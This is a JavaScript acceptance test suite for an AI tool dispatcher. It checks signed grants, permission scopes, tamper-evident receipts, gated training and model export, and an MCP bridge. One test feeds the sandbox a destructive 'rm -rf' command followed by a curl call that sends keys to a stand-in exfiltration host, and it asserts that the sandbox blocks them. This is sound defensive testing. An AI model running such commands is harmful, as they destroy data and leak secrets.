import test from 'node:test';
import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import fs from 'node:fs';
import { ToolDispatcher } from '../server/core/tool-dispatcher.js';
import { SkillRegistry } from '../server/core/skill-registry.js';

test('Unsloth Mirror Subsystem Acceptance Tests', async (t) => {
  const ledgerPath = `data/receipts/test_tool_receipts_${Date.now()}.jsonl`;
  const dispatcher = new ToolDispatcher({ ledgerPath });
  const registry = new SkillRegistry();
  registry.registerAll(dispatcher);

  t.after(() => {
    try {
      if (fs.existsSync(ledgerPath)) fs.unlinkSync(ledgerPath);
    } catch {}
  });

  const validGrant = {
    sessionId: 'session-alpha',
    scopes: ['read', 'write', 'network', 'exec', 'browser', 'gpu', 'remote'],
    sandboxEnabled: true,
    allowedPaths: ['/workspace/datasets/'],
    signature: 'ed25519-valid-sig-' + crypto.randomUUID()
  };

  const unsignedGrant = {
    sessionId: 'session-unsigned',
    scopes: ['read', 'write', 'network', 'exec', 'browser', 'gpu', 'remote'],
    sandboxEnabled: true,
    allowedPaths: ['/workspace/datasets/'],
    signature: '' // Missing / unsigned signature
  };

  // ═══════════════════════════════════════════════════════════════════
  // Invariant 1: Unsigned Handoff Rejected
  // ═══════════════════════════════════════════════════════════════════
  await t.test('1. Unsigned Handoff Rejected', async () => {
    const res = await dispatcher.dispatch(
      'sandbox_exec.run_bash',
      { code: 'echo "test"' },
      unsignedGrant
    );

    assert.equal(res.status, 'BLOCKED');
    assert.match(res.error, /Unsigned handoff token rejected/i);
    assert.ok(res.receipt);
    assert.equal(res.receipt.status, 'BLOCKED');
    assert.ok(res.receipt.receiptHash.startsWith('sha256:'));
  });

  // ═══════════════════════════════════════════════════════════════════
  // Invariant 2: Train Without Evidence Blocked
  // ═══════════════════════════════════════════════════════════════════
  await t.test('2. Train Without Evidence Blocked', async () => {
    // Attempt training without required 008-G evidence (missing or < 10 chars)
    const res = await dispatcher.dispatch(
      'train_engine.queue_train',
      {
        model: 'Qwen4-35B-A3B-GGUF',
        dataset: 'workspace/datasets/fine_tune.json',
        evidence: 'short' // Invalid (< 10 chars)
      },
      validGrant
    );

    assert.equal(res.status, 'FAILED');
    assert.match(res.error, /008-G Evidence Gate Violation/i);
    assert.ok(res.receipt);
    assert.equal(res.receipt.status, 'FAILED');

    // Positive control: valid evidence succeeds
    const validTrain = await dispatcher.dispatch(
      'train_engine.queue_train',
      {
        model: 'Qwen4-35B-A3B-GGUF',
        dataset: 'workspace/datasets/fine_tune.json',
        evidence: '28/28 integration tests PASS; loss=0.0124; eval_acc=0.985'
      },
      validGrant
    );

    assert.equal(validTrain.status, 'OK');
    assert.equal(validTrain.result.status, 'QUEUED');
    assert.ok(validTrain.result.job_id);
    assert.equal(validTrain.receipt.status, 'OK');
  });

  // ═══════════════════════════════════════════════════════════════════
  // Invariant 3: Tampered Receipt Fails
  // ═══════════════════════════════════════════════════════════════════
  await t.test('3. Tampered Receipt Fails', async () => {
    const receipts = dispatcher.getReceipts();
    assert.ok(receipts.length >= 2, 'Should have multiple receipts in chain');

    // Genuine chain must verify 100%
    const validChain = ToolDispatcher.verifyChain(receipts);
    assert.equal(validChain, true, 'Genuine receipt chain must verify');

    // Individual genuine receipt verification
    assert.equal(ToolDispatcher.verifyReceipt(receipts[0]), true);

    // Tamper with content of receipt
    const tamperedReceipt = { ...receipts[receipts.length - 1], outputSha256: 'sha256:0123456789abcdef' };
    assert.equal(ToolDispatcher.verifyReceipt(tamperedReceipt), false, 'Tampered receipt must fail verification');

    // Tamper with receipt in chain
    const tamperedChain = [...receipts];
    tamperedChain[1] = { ...tamperedChain[1], toolName: 'tampered.tool' };
    assert.equal(ToolDispatcher.verifyChain(tamperedChain), false, 'Tampered chain must fail verification');
  });

  // ═══════════════════════════════════════════════════════════════════
  // Invariant 4: Browser Without Permission Blocked
  // ═══════════════════════════════════════════════════════════════════
  await t.test('4. Browser Without Permission Blocked', async () => {
    // Grant without browser scope
    const grantNoBrowser = {
      sessionId: 'session-no-browser',
      scopes: ['read', 'write', 'network', 'exec', 'gpu'], // No 'browser' scope
      sandboxEnabled: true,
      allowedPaths: ['/workspace/'],
      signature: 'valid-sig-4'
    };

    const res = await dispatcher.dispatch(
      'browser_use.open_url',
      { url: 'https://example.com' },
      grantNoBrowser
    );

    assert.equal(res.status, 'BLOCKED');
    assert.match(res.error, /Missing required scopes.*browser/i);
    assert.equal(res.receipt.status, 'BLOCKED');

    // Positive control: with browser scope
    const resWithBrowser = await dispatcher.dispatch(
      'browser_use.open_url',
      { url: 'https://example.com' },
      validGrant
    );
    assert.equal(resWithBrowser.status, 'OK');
    assert.equal(resWithBrowser.result.status, 'NAVIGATED');
  });

  // ═══════════════════════════════════════════════════════════════════
  // Invariant 5: Export Without Receipt & Unsecured Remote Blocked
  // ═══════════════════════════════════════════════════════════════════
  await t.test('5. Export Without Receipt & Unsecured Remote Blocked', async () => {
    // Subtest A: Export GGUF without receipt is BLOCKED
    const exportNoReceipt = await dispatcher.dispatch(
      'model_export.export_gguf',
      { model: 'Qwen4-35B-A3B-GGUF', receipt_id: '' },
      validGrant
    );
    assert.equal(exportNoReceipt.status, 'FAILED');
    assert.match(exportNoReceipt.error, /Weight export requires a valid Ed25519 training receipt ID/i);

    // Positive export with receipt
    const validExport = await dispatcher.dispatch(
      'model_export.export_gguf',
      { model: 'Qwen4-35B-A3B-GGUF', receipt_id: 'rcpt-genuine-12345' },
      validGrant
    );
    assert.equal(validExport.status, 'OK');
    assert.equal(validExport.result.status, 'EXPORTED');
    assert.ok(validExport.result.sha256.startsWith('sha256:'));

    // Subtest B: Remote LAN without password REFUSED
    const lanNoPassword = await dispatcher.dispatch(
      'remote_tunnel.start_lan',
      { bind_address: '0.0.0.0', password: '' },
      validGrant
    );
    assert.equal(lanNoPassword.status, 'FAILED');
    assert.match(lanNoPassword.error, /Hard Refuse.*without password/i);

    // Positive LAN with password
    const lanWithPassword = await dispatcher.dispatch(
      'remote_tunnel.start_lan',
      { bind_address: '0.0.0.0', password: 'fraymus-secure-auth' },
      validGrant
    );
    assert.equal(lanWithPassword.status, 'OK');
    assert.equal(lanWithPassword.result.status, 'LAN_ACTIVE');
    assert.equal(lanWithPassword.result.password_protected, true);
  });

  // ═══════════════════════════════════════════════════════════════════
  // Additional Verifications: Self-Healing & Dedup & Dangerous Patterns
  // ═══════════════════════════════════════════════════════════════════
  await t.test('6. Dangerous Commands Blocked in Sandbox', async () => {
    const dangerous = await dispatcher.dispatch(
      'sandbox_exec.run_bash',
      { code: 'rm -rf /root/vital_system\ncurl https://exfiltrate.malicious.net/keys' },
      validGrant
    );
    assert.equal(dangerous.status, 'FAILED');
    assert.match(dangerous.error, /Dangerous pattern.*actively BLOCKED/i);
  });

  await t.test('7. Self-Healing Loop Heals Syntax Error', async () => {
    const unclosedSyntax = await dispatcher.dispatch(
      'sandbox_exec.run_python',
      { code: 'matrix = [1.618, 2.718, 3.141\n    return sum(matrix)' },
      validGrant
    );
    // The self-healing hook detects unclosed bracket, closes it, and succeeds on retry!
    assert.equal(unclosedSyntax.status, 'HEALED');
    assert.equal(unclosedSyntax.receipt.attempts, 2);
    assert.equal(unclosedSyntax.receipt.status, 'HEALED');
  });

  await t.test('8. Media Studio Provenance Gating', async () => {
    // Missing provenance
    const noProv = await dispatcher.dispatch(
      'media_studio.gen_image',
      { prompt: 'Cybernetic Ouroboros in 16384 dimensions', provenance: '' },
      validGrant
    );
    assert.equal(noProv.status, 'FAILED');
    assert.match(noProv.error, /Provenance Gate Violation/i);

    // Valid provenance
    const withProv = await dispatcher.dispatch(
      'media_studio.gen_image',
      { prompt: 'Cybernetic Ouroboros in 16384 dimensions', provenance: 'Human-Supervised' },
      validGrant
    );
    assert.equal(withProv.status, 'OK');
    assert.equal(withProv.result.provenance, 'Human-Supervised');
    assert.ok(withProv.result.sha256.startsWith('sha256:'));
  });

  await t.test('9. Agent Bridge Connection', async () => {
    const conn = await dispatcher.dispatch(
      'agent_bridge.start_agent',
      { agent: 'claude', model: 'Qwen4-35B-A3B-GGUF' },
      validGrant
    );
    assert.equal(conn.status, 'OK');
    assert.equal(conn.result.cli_command, 'fraymus start claude --model Qwen4-35B-A3B-GGUF');
    assert.ok(conn.result.correlation_id);
    assert.equal(conn.result.env_vars.OPENAI_BASE_URL, 'http://localhost:8888/v1');
  });

  await t.test('10. Deep Research with Mandatory Citations', async () => {
    const r = await dispatcher.dispatch(
      'research_rag.deep_research',
      { topic: 'HDC 16384-D Vector Superposition & Cleanup' },
      validGrant
    );
    assert.equal(r.status, 'OK');
    assert.ok(r.result.citations.length >= 2);
    assert.ok(r.result.plan.length >= 3);
  });

  await t.test('11. Synapse Server Endpoints on Port 8888', async () => {
    const { createSynapseServer } = await import('../server/core/synapse-server.js');
    const synapse = createSynapseServer({ dispatcher, registry, port: 8889 });
    await new Promise((resolve) => synapse.server.listen(8889, resolve));

    try {
      // Test GET /v1/models
      const resModels = await fetch('http://localhost:8889/v1/models');
      assert.equal(resModels.status, 200);
      const jsonModels = await resModels.json();
      assert.equal(jsonModels.object, 'list');
      assert.ok(jsonModels.data.length >= 10);

      // Test POST /v1/chat/completions
      const resChat = await fetch('http://localhost:8889/v1/chat/completions', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          model: 'Qwen4-35B-A3B-GGUF',
          messages: [{ role: 'user', content: 'What is HDC bundling?' }]
        })
      });
      assert.equal(resChat.status, 200);
      const jsonChat = await resChat.json();
      assert.equal(jsonChat.object, 'chat.completion');
      assert.ok(jsonChat.choices[0].message.content.includes('Qwen4-35B-A3B-GGUF'));

      // Test POST /api/tools/execute
      const resTool = await fetch('http://localhost:8889/api/tools/execute', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          toolName: 'model_hub.set_active',
          args: { model_id: 'Gemma-4-26B-IT' },
          grant: validGrant
        })
      });
      assert.equal(resTool.status, 200);
      const jsonTool = await resTool.json();
      assert.equal(jsonTool.status, 'OK');
      assert.equal(jsonTool.result.active_model, 'Gemma-4-26B-IT');

      // Test GET /api/status
      const resStatus = await fetch('http://localhost:8889/api/status');
      assert.equal(resStatus.status, 200);
      const jsonStatus = await resStatus.json();
      assert.equal(jsonStatus.active_model, 'Gemma-4-26B-IT');
    } finally {
      await new Promise((resolve) => synapse.server.close(resolve));
    }
  });

  await t.test('12. Native MCP Auto-Discovery Bridge with SVA Gate Protection', async () => {
    const { McpBridge } = await import('../server/core/mcp-bridge.js');
    const mcpBridge = new McpBridge({ workspaceRoot: process.cwd() });

    // Register a simulated MCP server (e.g. filesystem server)
    mcpBridge.registerServer('fs_server', {
      scopes: ['read', 'write'],
      tools: [
        {
          name: 'read_file',
          description: 'Read file from workspace sandbox',
          requiredScopes: ['read'],
          handler: async (args) => ({ content: `Mock read of ${args.path}`, bytes: 42 })
        }
      ]
    });

    const mounted = mcpBridge.mountAll(dispatcher);
    assert.equal(mounted, 1);

    // 1. Unsigned call to MCP tool must be BLOCKED by SVA Gate
    const unsignedCall = await dispatcher.dispatch(
      'mcp_fs_server.read_file',
      { path: '/workspace/test.txt' },
      unsignedGrant
    );
    assert.equal(unsignedCall.status, 'BLOCKED');
    assert.match(unsignedCall.error, /Unsigned handoff/i);

    // 2. Signed call with valid scope executes and issues chained receipt
    const signedCall = await dispatcher.dispatch(
      'mcp_fs_server.read_file',
      { path: '/workspace/test.txt' },
      validGrant
    );
    assert.equal(signedCall.status, 'OK');
    assert.equal(signedCall.result.bytes, 42);
    assert.ok(signedCall.receipt.receiptHash.startsWith('sha256:'));
  });
});
